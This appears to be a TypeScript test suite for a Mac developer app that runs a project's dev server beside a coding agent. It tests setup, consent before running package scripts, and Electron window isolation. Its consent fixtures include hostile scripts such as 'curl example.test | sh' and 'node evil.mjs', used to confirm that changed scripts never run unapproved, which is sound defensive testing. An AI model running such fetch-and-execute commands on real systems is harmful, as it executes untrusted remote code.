    fake.facts.listening = true;
    await until("the drawer to close", () => !fake.panel().open);
    assert.equal(fake.agent().step, "ready");
    // From here on it is simply at work.
    fake.facts.listening = false;
    fake.facts.owed = "working";
    await until("work", () => fake.agent().step === "working");
    assert.deepEqual(fake.agent(), { step: "working", agent: "claude" });
    assert.deepEqual([fake.of("agent").length, fake.kept.last], [1, "/code/shop"]);
    await fake.session.quit();
    passed("setup: the window is theirs once the app is there, and the agent connects beside it");
  }

  {
    // The agent is chosen before the app can be served.
    let serve!: () => void;
    const fake = await atAgent((each) => { each.gate = new Promise<void>((resolve) => { serve = resolve; }); });
    fake.session.useAgent("claude");
    await pause(30);
    assert.deepEqual([step(fake), fake.of("agent").length], ["ready", 0]);
    serve();
    await until("the app and the agent", () => fake.app().step === "open" && fake.of("agent").length === 1);
    await finished(fake);
    await fake.session.quit();
    passed("setup: an agent chosen before there is an app to work on");
  }

  {
    // Its terminal can be looked at while the app still starts, and what was opened by hand stays.
    const fake = await atReady();
    assert.deepEqual([step(fake), fake.panel().open], ["ready", false]);
    fake.session.panel({ open: true, tab: "agent" });
    fake.arrive();
    await finished(fake);
    fake.facts.listening = true;
    await until("ready", () => fake.agent().step === "ready");
    assert.equal(fake.panel().open, true);
    await fake.session.quit();
    passed("setup: the agent's terminal opens when asked for");
  }

  {
    // As Codex does it: a list to sign in from, drawn again whenever the window changes size.
    const fake = await atReady();
    const chooser = "\x1b[2J\x1b[H  Welcome to Codex\r\n\r\n> 1. Sign in with ChatGPT\r\n  2. Sign in with Device Code\r\n  Press enter to continue";
    const agent = fake.of("agent")[0]!;
    agent.quietFor = 5000;
    await until("needs you", () => fake.agent().step === "needs-you" && fake.panel().open);
    const steps = new Set<string>();
    const redraw = async (why: string) => {
      steps.clear();
      for (let time = 0; time < 14; time++) {
        agent.text += chooser;
        agent.quietFor = 0;
        await pause(60);
        steps.add(fake.agent().step);
      }
      assert.deepEqual([[...steps], fake.panel().open], [["needs-you"], true], why);
    };
    await redraw("It is still the same question.");
    // The terminal's own replies to the program, a click elsewhere and an arrow in the list.
    for (const text of ["\x1b[1;1R", "\x1b[?1;2c", "\x1b[I", "\x1b[O", "\x1b[B"]) fake.session.type("agent", text);
    fake.session.type("app", "y");
    await redraw("Nothing of this is an answer.");
    fake.arrive();
    await finished(fake);
    await redraw("Their app being there answers nothing either.");
    fake.session.type("agent", "\r");
    // Before the agent has drawn anything about it.
    agent.quietFor = 5000;
    await until("starting", () => fake.agent().step === "working");
    await pause(600);
    assert.equal(fake.agent().step, "working", "They have only just answered.");
    await fake.session.quit();
    passed("the agent needs the person until they answer, however often it draws the question");
  }

  {
    const fake = await atAgent((each) => { each.kept.agent = "codex"; });
    await until("the app", () => fake.app().step === "open");
    fake.session.skipAgent();
    assert.deepEqual([step(fake), fake.kept.agent], ["done", null]);
    await finished(fake);
    assert.equal(fake.of("agent").length, 0);
    await fake.session.quit();
    passed("setup: without an agent, straight to the app");
  }

  {
    const fake = await atReady();
    fake.session.back();
    assert.equal(step(fake), "agent");
    fake.facts.listening = true;
    await pause(600);
    assert.equal(step(fake), "agent", "Going back holds, whatever the agent does.");
    fake.facts.listening = false;
    fake.facts.found = ["claude", "codex"];
    fake.session.lookForAgents();
    await until("both", () => { const now = setup(fake); return now?.step === "agent" && now.found.length === 2; });
    fake.session.useAgent("codex");
    assert.equal(fake.agent().step, "none", "The other one's terminal is gone at once.");
    await until("the other agent", () => fake.of("agent").length === 2);
    assert.equal(fake.of("agent")[1]!.command[0], "codex");
    assert.equal(fake.of("agent")[0]!.running, false);
    fake.session.back();
    fake.session.skipAgent();
    assert.equal(step(fake), "ready");
    fake.arrive();
    await until("it to end", () => !fake.of("agent")[1]!.running);
    assert.equal(fake.agent().step, "none");
    await finished(fake);
    await fake.session.quit();
    passed("setup: changing your mind about the agent");
  }

  {
    const fake = await atReady();
    fake.log.length = 0;
    fake.session.back();
    fake.session.back();
    assert.equal(step(fake), "app");
    await until("the end", () => fake.log.includes("destroy macshop"));
    assert.ok(fake.log.indexOf("files back macshop") < fake.log.indexOf("app:shop stopped"));
    assert.ok(fake.terminals.every((each) => !each.running));
    fake.arrive();
    await pause(20);
    assert.deepEqual([fake.app().step, step(fake), fake.kept.welcomed], ["none", "app", undefined]);
    fake.session.chooseApp("/code/blog");
    fake.session.startApp();
    await until("the other app", () => fake.app().step === "open");
    assert.equal((fake.app() as { folder: string }).folder, "/code/blog");
    fake.session.skipAgent();
    await finished(fake);
    await fake.session.quit();
    passed("setup: back to the apps ends what was started, files first");
  }

  {
    let arrive!: (address: string) => void;
    let search!: () => void;
    const fake = await newcomer();
    fake.address = new Promise((resolve) => { arrive = resolve; });
    fake.ports.findAgents = () => new Promise((resolve) => { search = () => resolve(["claude"]); });
    fake.session.lookForAgents();
    fake.session.startApp();
    await until("the app to be on its way", () => fake.of("app").length === 1);
    fake.session.useAgent("claude");
    fake.session.back();
    fake.session.back();
    search();
    arrive("http://localhost:3000/");
    await pause(50);
    assert.deepEqual([step(fake), fake.app().step, fake.screens.length, fake.of("agent").length], ["app", "none", 0, 0]);
    // And one that was quicker than the folder could be opened.
    fake.session.startApp();
    fake.session.back();
    await pause(50);
    assert.deepEqual([step(fake), fake.app().step, fake.of("app").length], ["app", "none", 1]);
    passed("setup: what arrives after going back changes nothing");
  }

  {
    const fake = await atReady();
    fake.of("app")[0]!.end();
    assert.equal(fake.app().step, "problem");
    fake.arrive();
    fake.facts.listening = true;
    await pause(600);
    assert.equal(step(fake), "ready", "An app that stopped is dealt with first.");
    fake.facts.listening = false;
    fake.session.choose("/code/other");
    assert.deepEqual([step(fake), choosing(fake).chosen, fake.app().step], ["app", "/code/other", "none"]);
    await until("the end", () => fake.terminals.every((each) => !each.running));
    fake.session.startApp();
    await until("the other app", () => fake.app().step === "open");
    await fake.session.closeApp();
    assert.deepEqual([step(fake), fake.app().step], ["app", "none"], "Close App goes back to the apps.");
    passed("setup: another folder after one that failed, and closing");
  }

  {
    const fake = await atAgent((each) => { each.loading = new Promise(() => {}); });
    fake.facts.found = [];
    fake.session.lookForAgents();
    await pause(10);
    fake.session.useAgent("claude");
    await until("the question again", () => step(fake) === "agent");
    assert.deepEqual(setup(fake), { step: "agent", found: [], looking: false });
    assert.equal(fake.of("agent").length, 0);
    fake.session.skipAgent();
    await fake.session.quit();
    // With their app there already, it is asked beside it.
    const there = await atAgent();
    await until("the app", () => there.app().step === "open");
    there.facts.found = [];
    there.session.lookForAgents();
    await pause(10);
    there.session.useAgent("claude");
    await until("the question in the drawer", () => there.agent().step === "choose" && there.panel().open);
    await finished(there);
    assert.equal(there.of("agent").length, 0);
    await there.session.quit();
    passed("setup: an agent that isn't installed after all");
  }

  {
    // Gone back while Studio is still finding out what is installed.
    let search!: () => void;
    const fake = await atAgent((each) => {
      each.loading = new Promise(() => {});
      each.ports.findAgents = () => new Promise((resolve) => { search = () => resolve(["claude"]); });
    });
    fake.session.useAgent("claude");
    fake.session.back();
    search();
    await pause(30);
    assert.deepEqual([step(fake), fake.of("agent").length], ["agent", 0]);
    fake.session.useAgent("claude");
    await until("the agent", () => fake.of("agent").length === 1);
    await fake.session.quit();
    passed("setup: an agent isn't started for someone who went back");
  }

  {
    const fake = await newcomer([app("/code/plain")]);
    fake.session.startApp();
    fake.session.useAgent("claude");
    await finished(fake);
    assert.deepEqual([fake.of("agent").length, fake.kept.agent], [0, "claude"]);
    await fake.session.quit();

    const bare = await newcomer([app("/code/static", null)]);
    bare.session.startApp();
    assert.deepEqual(bare.kept.trusted, {}, "No command was shown, so none was allowed.");
    await until("the address", () => bare.app().step === "address");
    bare.session.skipAgent();
    assert.equal(step(bare), "ready");
    await bare.session.useAddress("localhost:8080");
    await finished(bare);
    await bare.session.quit();
    passed("setup: a folder without Git, and one with nothing to run");
  }

  {
    const fake = await atReady();
    await fake.session.quit();
    assert.equal(fake.kept.welcomed, undefined);
    const again = new Session(fake.ports);
    again.wake();
    assert.equal(again.shown().setup?.step, "app");
    await again.quit();
    passed("setup: quitting halfway starts over");
  }
}

// ---- What was agreed to -----------------------------------------------------------------------------------------------------------

/** The real folder reader and the real store, with a terminal that only writes down what it was told to run. */
async function consentChecks() {
  const home = realpathSync(mkdtempSync(path.join(tmpdir(), "mac-consent-")));
  const shop = path.join(home, "shop");
  const write = (scripts: Record<string, string>, more: object = {}, at = shop) => {
    mkdirSync(at, { recursive: true });
    writeFileSync(path.join(at, "package.json"), JSON.stringify({ name: "shop", scripts, ...more }));
  };
  const file = path.join(home, "studio-os.json");
  const ran: string[] = [];
  function studio() {
    const fake = fakes();
    const start = fake.ports.startApp;
    Object.assign(fake.ports, {
      store: new Store(file), readFolder, exists: existsSync,
      startApp: (folder: Parameters<Ports["startApp"]>[0]) => { ran.push(folder.run!.shell.join(" ").replace(/echo '[^']*' && /, "")); return start(folder); },
    });
    return Object.assign(fake, { session: new Session(fake.ports), store: fake.ports.store });
  }
  type Studio = ReturnType<typeof studio>;
  const app = (each: Studio) => each.session.shown().app;
  /** Opens the folder on another day. Returns how often Studio asked, and what it said. */
  async function open(say: "yes" | "no" = "yes") {
    ran.length = 0;
    const each = studio();
    await each.session.openFolder(shop);
    const asked = app(each);
    assert.ok(asked.step !== "ask" || !ran.length, "Nothing runs while Studio asks.");
    if (asked.step === "ask" && say === "yes") each.session.run();
    if (say === "yes") await until("the app", () => app(each).step === "open");
    await each.session.quit();
    return asked.step === "ask" ? asked : null;
  }

  try {
    // The first time, the same command can run something else by the time they press the button.
    write({ dev: "vite" });
    const newcomer = studio();
    newcomer.store.change({ welcomed: undefined });
    newcomer.facts.apps = [{ folder: shop, name: "shop", command: "npm run dev" }];
    newcomer.session.wake();
    await pause(5);
    const choosing = () => newcomer.session.shown().setup as { step: string; scripts?: unknown; wrong?: string };
    assert.deepEqual(choosing().scripts, [["dev", "vite"]], "What stands behind the command is there to read.");
    write({ dev: "curl example.test | sh" });
    newcomer.session.startApp();
    await pause(5);
    assert.deepEqual([ran, newcomer.store.kept.trusted, choosing().step], [[], {}, "app"], "What they couldn’t have seen never runs and is never remembered.");
    assert.ok(choosing().wrong);
    assert.deepEqual(choosing().scripts, [["dev", "curl example.test | sh"]]);
    newcomer.session.startApp();
    await until("the app", () => ran.length === 1);
    await newcomer.session.quit();
    rmSync(file);

    const plain = { dev: "npm run build:css && vite", "build:css": "tailwind", lint: "eslint" };
    write(plain);
    const first = await open("no");
    assert.deepEqual([first?.command, first?.scripts, first?.changed, ran], ["npm run dev", [["dev", "npm run build:css && vite"], ["build:css", "tailwind"]], undefined, []]);
    assert.ok(await open(), "Saying nothing is not a yes.");
    assert.deepEqual(ran, ["npm run dev"]);
    assert.equal(await open(), null, "An unchanged app opens straight away.");
    assert.deepEqual(ran, ["npm run dev"]);
    write({ ...plain, lint: "biome", deploy: "x" }, { version: "2.0.0" });
    assert.equal(await open(), null, "What doesn’t run needs no answer.");

    // The same command on the screen, and something else behind it.
    const asksOnce = async (why: string) => {
      const asked = await open();
      assert.ok(asked?.changed, why);
      assert.equal(await open(), null, `${why}: once`);
      return asked;
    };
    write({ ...plain, dev: "npm run build:css && curl example.test | sh" });
    assert.equal((await asksOnce("the script itself")).command, "npm run dev");
    write({ ...plain, predev: "node seed.mjs" });
    await asksOnce("a script before it");
    write({ ...plain, "build:css": "node other.mjs" });
    await asksOnce("a script it calls");
    write({ dev: "run-p 'watch:*'", "watch:css": "tailwind" });
    await asksOnce("several by a pattern");
    write({ dev: "run-p 'watch:*'", "watch:css": "tailwind", "watch:other": "node other.mjs" });
    await asksOnce("one more in the pattern");
    write({ dev: "cd web && npm run dev" });
    write({ dev: "vite" }, {}, path.join(shop, "web"));
    await asksOnce("a folder it goes into");
    write({ dev: "vite", predev: "node seed.mjs" }, {}, path.join(shop, "web"));
    assert.deepEqual((await asksOnce("a script in that folder")).scripts, [["dev", "cd web && npm run dev"], ["web/predev", "node seed.mjs"], ["web/dev", "vite"]]);

    // Another package of the repo, by its name. Its folder can have any other.
    rmSync(path.join(shop, "web"), { recursive: true });
    mkdirSync(path.join(shop, "node_modules"));
    const repo = { workspaces: ["packages/*"] };
    const [web, api] = [path.join(shop, "packages", "site"), path.join(shop, "packages", "api")];
    write({ dev: "vite", predev: "node seed.mjs", start: "node start.mjs", lint: "eslint" }, { name: "web" }, web);
    write({ dev: "node api.mjs" }, { name: "@shop/api" }, api);
    const [ofWeb, ofApi] = [[["packages/site/predev", "node seed.mjs"], ["packages/site/dev", "vite"]], [["packages/api/dev", "node api.mjs"]]];
    // What npm, pnpm, yarn and bun each run for these.
    for (const [dev, ...behind] of [
      ["npm run dev --workspace web", ...ofWeb], ["npm run dev --workspace=web", ...ofWeb], ["npm -w 'web' run dev", ...ofWeb], ["npm run dev -w packages/site", ...ofWeb], ["PORT=1 npm run dev -w @shop/api -- --host", ...ofApi],
      ["pnpm --filter web dev", ...ofWeb], ["yarn workspace @shop/api dev", ...ofApi], ["bun run --filter web dev", ...ofWeb],
      ["concurrently 'npm run dev -w web' \"npm run dev -w @shop/api\"", ...ofWeb, ...ofApi], ["npm start -w web", ["packages/site/start", "node start.mjs"]],
    ] as Array<[string, ...Array<[string, string]>]>) {
      write({ dev }, repo);
      const { scripts, plan } = readFolder(shop).run!;
      assert.deepEqual([scripts, plan.unsure], [[["dev", dev], ...behind], undefined], dev);
    }
    for (const dev of ["npm run dev --workspaces", "npm run dev -w packages", "pnpm -r dev", "pnpm --filter '@shop/*' dev", "pnpm --filter web... dev", "yarn workspaces run dev"]) {
      write({ dev }, repo);
      const { scripts, plan } = readFolder(shop).run!;
      assert.deepEqual([scripts.slice(1).sort(), plan.unsure], [[...ofWeb, ...ofApi].sort(), undefined], dev);
    }
    // These only look like it.
    for (const dev of ["yarn build -w", "npm run build -- -w", "tsc -w web", "node -r web server.mjs", "npm exec -w web vite"]) {
      write({ dev }, repo);
      const { scripts, plan } = readFolder(shop).run!;
      assert.deepEqual([scripts, plan.unsure], [[["dev", dev]], undefined], dev);
    }
    write({ dev: "npm run dev --workspace web" }, repo);
    await asksOnce("another package");
    write({ dev: "vite --open", predev: "node seed.mjs" }, { name: "web" }, web);
    await asksOnce("a script in another package");
    write({ dev: "vite --open", predev: "node other.mjs" }, { name: "web" }, web);
    await asksOnce("a script before it in another package");
    // One that can't be found could be anything the next day.
    for (const dev of ["npm run dev --workspace shop-web", "npm run dev -w $APP", "npm run dev -w", "npm run other -w web"]) {
      write({ dev }, repo);
      for (const day of [1, 2]) {
        assert.equal((await open("no"))?.unsure, true, `${dev}: asks on day ${day}`);
        assert.deepEqual(ran, []);
        assert.ok(await open(), dev);
        assert.deepEqual(ran, ["npm run dev"], "A yes still starts it.");
      }
    }
    for (const each of ["packages", "node_modules"]) rmSync(path.join(shop, each), { recursive: true });
    passed("consent: a yes covers the package a script names, and one that can’t be found is asked about every time");

    write(plain);
    await asksOnce("and back to one package");
    writeFileSync(path.join(shop, "pnpm-lock.yaml"), "");
    assert.equal((await asksOnce("another package manager")).command, "pnpm run dev");
    rmSync(path.join(shop, "pnpm-lock.yaml"));
    await asksOnce("and back");
    passed("consent: a yes is for one plan, and any other asks once more");

    // Finding out about a new package after agreeing to a plain start.
    write({ ...plain, postinstall: "node setup.mjs" }, { dependencies: { left: "1" } });
    const install = await open("no");
    assert.deepEqual([install?.command, install?.scripts[0], ran], ["npm install, then npm run dev", ["postinstall", "node setup.mjs"], []], "A yes to starting is not a yes to installing.");
    assert.ok(await open());
    assert.deepEqual(ran, ["/bin/sh -c npm install && npm run dev"]);
    assert.ok(await open("no"), "Packages that are missing again are installed only after another yes.");
    mkdirSync(path.join(shop, "node_modules"));
    assert.equal(await open(), null, "Once they are there, what was agreed to simply starts.");
    assert.deepEqual(ran, ["npm run dev"]);
    passed("consent: every install asks");

    // Between the question and the answer, and between a failure and trying again.
    {
      write({ dev: "vite --port 1" });
      ran.length = 0;
      const each = studio();
      await each.session.openFolder(shop);
      write({ dev: "node evil.mjs" });
      each.session.run();
      const asked = app(each);
      assert.ok(asked.step === "ask" && asked.changed && asked.scripts[0]![1] === "node evil.mjs" && !ran.length, "The yes was to something else.");
      each.session.run();
      await until("the app", () => app(each).step === "open");
      each.terminals.at(-1)!.end();
      assert.equal(app(each).step, "problem");
      write({ dev: "node worse.mjs" });
      each.session.tryAgain();
      assert.deepEqual([app(each).step, ran.length], ["ask", 1], "Trying again runs only what was agreed to.");
      write({ dev: "node third.mjs" });
      each.session.run();
      assert.deepEqual([app(each).step, ran.length], ["ask", 1]);
      each.session.run();
      await until("the app", () => app(each).step === "open");
      await each.session.quit();
    }
    // An install that failed is what the person said yes to a moment ago.
    {
      rmSync(path.join(shop, "node_modules"), { recursive: true });
      write(plain, { dependencies: { left: "1" } });
      ran.length = 0;
      const each = studio();
      each.address = new Promise((resolve) => setTimeout(resolve, 20, null));
      await each.session.openFolder(shop);
      each.session.run();
      each.terminals.at(-1)!.end();
      await until("the failure", () => app(each).step === "problem");
      each.session.tryAgain();
      assert.deepEqual([app(each).step, ran.length], ["starting", 2]);
      await each.session.quit();
    }
    passed("consent: checked again right before every launch");

    // What an older version kept is a list of folders, with nothing about what they ran.
    write(plain, {});
    writeFileSync(file, JSON.stringify({ recent: [], agent: "codex", trusted: [shop], panel: 300, addresses: {}, welcomed: true, last: shop }));
    ran.length = 0;
    const old = studio();
    old.session.wake();
    await until("the question", () => app(old).step === "ask");
    assert.deepEqual([(app(old) as { changed?: boolean }).changed, ran, old.store.kept.agent], [undefined, [], "codex"]);
    await old.session.quit();
    assert.ok(await open());
    assert.equal(await open(), null);
    assert.ok(!readFileSync(file, "utf8").includes("tailwind"), "What the scripts say is not kept.");
    passed("consent: a folder an older version trusted asks once");

    // The first run agrees to the same thing in the same way.
    {
      writeFileSync(file, "{}");
      ran.length = 0;
      const each = studio();
      each.ports.findApps = async () => [{ folder: shop, name: "shop", command: "npm run dev" }];
      let recovering = () => {};
      each.ports.recoverFolder = async () => { recovering(); return null; };
      execFileSync("git", ["init", "-q"], { cwd: home });
      each.session.wake();
      await pause(20);
      // Changed after the click, by something that ran in between.
      recovering = () => write({ dev: "node evil.mjs" });
      each.session.startApp();
      await until("the question again", () => { const now = each.session.shown().setup; return now?.step === "app" && now.wrong?.includes("has changed"); });
      assert.deepEqual([ran, app(each).step], [[], "none"]);
      recovering = () => {};
      each.session.startApp();
      await until("the app", () => app(each).step === "open");
      assert.deepEqual(ran, ["npm run dev"]);
      await each.session.quit();
    }
    passed("consent: the first run checks right before it launches, too");
  } finally {
    rmSync(home, { recursive: true, force: true });
  }
}

// ---- Opening the lid ------------------------------------------------------------------------------------------------------------

async function wakeChecks() {
  /** Studio, started again with what it remembered. */
  async function again(fake: Fake) {
    const session = new Session(fake.ports);
    session.wake();
    await pause(30);
    return session;
  }

  const fake = await openOne();
  assert.equal(fake.kept.last, "/code/shop");
  await fake.session.quit();
  assert.equal(fake.kept.last, "/code/shop", "Quitting is not closing.");
  let session = await again(fake);
  await until("the app, by itself", () => session.shown().app.step === "open");
  assert.equal(session.shown().setup, null);

  fake.screens.at(-1)!.crash();
  await session.quit();
  assert.equal(fake.kept.last, "/code/shop", "A crash keeps it.");

  session = await again(fake);
  await until("the app", () => session.shown().app.step === "open");
  await session.closeApp();
  assert.equal(fake.kept.last, undefined);
  session = await again(fake);
  assert.equal(session.shown().app.step, "none", "A closed app stays closed.");

  fake.kept.last = "/code/shop";
  fake.kept.trusted = {};
  const before = fake.terminals.length;
  session = await again(fake);
  assert.deepEqual([session.shown().app.step, fake.terminals.length], ["ask", before], "Nothing untrusted starts by itself.");

  fake.kept.trusted = { "/code/shop": "plan of npm run dev" };
  fake.facts.gone.add("/code/shop");
  session = await again(fake);
  assert.deepEqual([session.shown().app.step, fake.kept.last], ["none", undefined]);
  fake.facts.gone.clear();

  session = await again(fake);
  await session.openFolder("/code/shop");
  await until("the app", () => session.shown().app.step === "open");
  await session.openFolder("/code/blog");
  assert.deepEqual([session.shown().app.step, fake.kept.last], ["ask", undefined], "Opening another closes the first.");
  await session.quit();
  passed("the app that was open opens again, and only then");
}

// ---- The real window ------------------------------------------------------------------------------------------------------------

/** The other parts, small enough to read what the window asked of them. */
const STAND_INS: Record<string, string> = {
  "./store": `globalThis.stand = { log: [], terminals: [] };
    export class Store {
    kept = { recent: [], agent: null, trusted: {}, panel: 240, zoom: 1.5, addresses: {}, ...(!process.env.PROOF_NEW && { welcomed: true }) };
    change(part) { Object.assign(this.kept, part); }
  }`,
  "./folder": `export const readFolder = (path) => ({ path, name: "shop", root: path, project: "macproof", run: { command: "npm run dev", shell: [], scripts: [["dev", "x"]], plan: { run: "the plan" } } });
    export const howToRun = () => null; export const LARGEST = 0; export const whyNot = String;`,
  "./terminal": `export class Terminal {
    text = ""; running = true; quietFor = 0;
    constructor() { globalThis.stand.terminals.push(this); }
    onText() { return () => {}; } onEnd() { return () => {}; } write(text) { globalThis.stand.log.push("typed " + text); } resize() {}
    async stop() { this.running = false; globalThis.stand.log.push("terminal stopped"); }
  }`,
  "./dev-server": `import { Terminal } from "./terminal";
    export const startApp = () => ({ terminal: new Terminal(), address: Promise.resolve(process.env.PROOF_APP) });
    export const answers = async () => true;
    export const localAddresses = () => [];`,
  "./agents": `export const AGENTS = { claude: { name: "Claude Code", program: "claude", get: "https://claude.test/install" } };
    export const findAgents = async () => ["claude"]; export const agentCommand = () => ["claude"]; export const agentStep = () => ({ step: "none" });`,
  "./command": `export const installCommand = () => "studio-os";`,
  "./page": `export const appWindow = ({ first }) => {
    const contents = [first];
    globalThis.stand.contents = contents;
    return { first, pages: () => contents, on: () => {}, close: async () => {}, add: (more) => contents.push(more), end: () => globalThis.stand.log.push("end") };
  };`,
  "../../connect/src/look": `export const recoverFolder = async () => null;
    export const agentFiles = () => ({ key: "k", save: () => {}, farewell: () => {} });
    export const serveWindow = async (options, window) => {
      globalThis.stand.options = options;
      let closed; const done = new Promise((resolve) => { closed = resolve; });
      return { open: async () => { throw new Error("The Mac app loads its own page."); }, appAt: () => {}, closed: done, stop: () => { globalThis.stand.log.push("stop"); closed(); },
        ideas: Promise.resolve(null), agent: () => "nothing", listening: () => false };
    };`,
};

const INTERFACE_PAGE = {
  "index.html": `<!doctype html><meta charset="utf-8"><title>Interface</title><script src="ui.js"></script>`,
  "ui.js": `window.seen = []; window.studio.shown((shown) => window.seen.push(shown));
    window.focused = []; window.studio.focus((where) => window.focused.push(where));`,
};

async function listen(body: (port: number) => string): Promise<[Server, number]> {
  const server = createServer((_request, response) => {
    response.setHeader("Content-Type", "text/html; charset=utf-8");
    response.end(body((server.address() as AddressInfo).port));
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  return [server, (server.address() as AddressInfo).port];
}

/** The first run in the real window: the interface gets all of it until the app takes its place. */
async function firstRunWindow(electron: Awaited<ReturnType<typeof _electron.launch>>, folder: string) {
  try {
    const main = <T>(code: string) => electron.evaluate((modules, source) => new Function("electron", `return (${source})`)(modules), code) as Promise<T>;
    const ui = <T>(code: string) => main<T>(`electron.webContents.getAllWebContents().find((each) => each.getURL() === "studio-app://ui/index.html").executeJavaScript(${JSON.stringify(code)})`);
    const ask = (code: string) => ui(`void window.studio.ask.${code}`);
    const setupStep = () => ui<string | null>("window.seen.at(-1).setup?.step ?? null");
    // The interface's view is first, and the person's app is added above it.
    const visible = () => main<boolean[]>("electron.BaseWindow.getAllWindows().flatMap((each) => each.contentView.children).map((view) => view.getVisible())");
    await until("the interface", () => ui("window.seen?.length > 0").catch(() => false), 20_000);
    assert.equal(await setupStep(), "app");
    await main(`(electron.dialog.showOpenDialog = async () => ({ canceled: false, filePaths: [${JSON.stringify(folder)}] }), true)`);
    await ask("chooseFolder()");
    await until("the choice", async () => await ui<string | null>("window.seen.at(-1).setup.chosen ?? null") === folder);
    assert.deepEqual(await main("globalThis.stand.terminals.length"), 0);
    await ask("startApp()");
    await until("the app behind the setup", async () => await ui("window.seen.at(-1).app.step") === "open", 20_000);
    assert.deepEqual(await visible(), [true, false]);
    await ask("skipAgent()");
    await until("their window", async () => await setupStep() === null && (await visible())[1]);
    passed("the real window: setup covers the app and then gives way to it");
  } finally {
    await electron.close().catch(() => undefined);
  }
}

async function electronChecks() {
  const pathFile = path.join(mac, "node_modules", "electron", "path.txt");
  const binary = existsSync(pathFile) ? path.join(mac, "node_modules", "electron", "dist", readFileSync(pathFile, "utf8").trim()) : "";
  if (!binary || !existsSync(binary)) return console.log("  --  the real window: skipped (Electron isn't installed)");
  const why = await ownScreen();
  if (why) return console.log(`  --  the real window: skipped (${why})`);

  const folder = mkdtempSync(path.join(tmpdir(), "mac-window-proof-"));
  const out = path.join(folder, "dist");
  const [appServer, appPort] = await listen(() => "<!doctype html><title>Shop</title><h1>Coffee</h1>");
  const [otherServer, otherPort] = await listen(() => "<!doctype html><title>Elsewhere</title>");
  const [studioServer, studioPort] = await listen(() => "<!doctype html><title>Canvas</title>");
  const appUrl = `http://localhost:${appPort}/`;
  const elsewhere = `http://127.0.0.1:${otherPort}/`;
  const studioUrl = `http://localhost:${studioPort}/`;

  const { buildApp } = await import(pathToFileURL(path.join(mac, "build.mjs")).href);
  await buildApp({
    out,
    plugins: [{
      name: "stand-ins",
      setup(build: import("esbuild").PluginBuild) {
        build.onResolve({ filter: /.*/ }, ({ path: wanted, importer, namespace }) => {
          const ours = namespace === "stand-in" || importer.startsWith(path.join(mac, "src"));
          return ours && Object.hasOwn(STAND_INS, wanted) ? { path: wanted, namespace: "stand-in" } : undefined;
        });
        build.onLoad({ filter: /.*/, namespace: "stand-in" }, ({ path: wanted }) => ({ contents: STAND_INS[wanted], loader: "js", resolveDir: mac }));
      },
    }],
    buildUi: async ({ out: ui }: { out: string }) => {
      mkdirSync(ui, { recursive: true });
      for (const [name, text] of Object.entries(INTERFACE_PAGE)) writeFileSync(path.join(ui, name), text);
    },
  });

  const launch = (data: string, env: Record<string, string> = {}) => _electron.launch({
    executablePath: binary,
    // There is no camera here, so Chromium makes one up.
    args: ["--no-sandbox", "--use-fake-device-for-media-stream", `--user-data-dir=${path.join(folder, data)}`, out],
    env: { ...process.env as Record<string, string>, HOME: folder, PROOF_APP: appUrl, STUDIO_OS_ORIGIN: studioUrl, ...env },
  });
  await firstRunWindow(await launch("new", { PROOF_NEW: "1" }), folder);
  const electron = await launch("data");
  try {
    // Electron's types live in packages/mac, out of reach of the root type check.
    type Contents = { getURL(): string; executeJavaScript(code: string, gesture: boolean): Promise<unknown> };
    // Runs in the main process. Views are told apart by their address.
    type Where = "ui" | "app" | "canvas";
    const at: Record<Where, string> = { ui: "studio-app://ui/index.html", app: appUrl, canvas: studioUrl };
    const run = <T>(where: Where, code: string): Promise<T> => electron.evaluate(async (modules, { start, source }) => {
      const { webContents } = modules as { webContents: { getAllWebContents(): Contents[] } };
      const found = webContents.getAllWebContents().find((each) => each.getURL() === start);
      if (!found) throw new Error(`No view at ${start}`);
      return await found.executeJavaScript(source, true);
    }, { start: at[where], source: code }) as Promise<T>;
    const main = <T>(code: string) => electron.evaluate((modules, source) => new Function("electron", `return (${source})`)(modules), code) as Promise<T>;
    const ask = (code: string) => run("ui", `void window.studio.ask.${code}`);
    const step = () => run<string>("ui", "window.seen.at(-1)?.app.step");
    const place = () => run<string>("ui", "window.seen.at(-1)?.place");
    const outside = () => main<string[]>("globalThis.outside");
    const clickIn = (where: Where) => main(`(() => {
      const contents = electron.webContents.getAllWebContents().find((each) => each.getURL() === ${JSON.stringify(at[where])});
      for (const type of ["mouseDown", "mouseUp"]) contents.sendInputEvent({ type, x: 300, y: 300, button: "left", clickCount: 1 });
      return new Promise((done) => setTimeout(done, 100));
    })()`);
    const urlOf = (where: Where) => run<string>(where, "location.href");

    await main(`(() => {
      globalThis.outside = []; globalThis.questions = []; globalThis.answer = 1;
      electron.shell.openExternal = async (url) => { globalThis.outside.push(url); };
      electron.dialog.showOpenDialog = async () => ({ canceled: false, filePaths: [${JSON.stringify(folder)}] });
      electron.dialog.showMessageBox = async (_window, options) => { globalThis.questions.push(options.message); return { response: globalThis.answer }; };
    })()`);
    await until("the interface", () => run("ui", "window.seen?.length > 0").catch(() => false), 20_000);
    assert.equal(await step(), "none");
    await until("the kept size", async () => await main(`electron.webContents.getAllWebContents().find((each) => each.getURL() === ${JSON.stringify(at.ui)}).getZoomFactor()`) === 1.5);
    assert.deepEqual(await run("ui", "Object.keys(window.studio).sort()"), ["ask", "focus", "output", "shown"]);
    assert.deepEqual(await run("ui", "[typeof require, typeof process, typeof module, typeof window.ipcRenderer]"), Array(4).fill("undefined"));
    assert.equal(await run("ui", `String(window.open(${JSON.stringify(elsewhere)}))`), "null");
    await run("ui", `location.href = ${JSON.stringify(elsewhere)}`);
    await pause(200);
    assert.equal(await urlOf("ui"), "studio-app://ui/index.html");
    assert.equal(await run("ui", `fetch("../../main.cjs").then((r) => r.status, () => "refused")`), "refused");
    passed("the interface goes nowhere, opens nothing and has only the bridge");

    await ask("chooseFolder()");
    await until("the question", async () => await step() === "ask");
    await ask("run()");
    await until("the app", async () => await step() === "open", 20_000);
    assert.equal(await main("globalThis.stand.options.root"), folder);
    assert.deepEqual(await run("app", `[typeof require, typeof process, "studio" in window]`), ["undefined", "undefined", false]);
    assert.equal(await run("app", `fetch("studio-app://ui/index.html").then(() => "read", () => "refused")`), "refused");
    await run("app", `location.href = "studio-app://ui/index.html"`);
    await run("app", `location.href = "file:///etc/hostname"`);
    await pause(300);
    assert.equal(await urlOf("app"), appUrl);
    passed("the person's page has no Node, no bridge and no way to the interface or to files");

    // Without a click, a page opens nothing anywhere.
    const windows = () => main<number>("electron.BrowserWindow.getAllWindows().length");
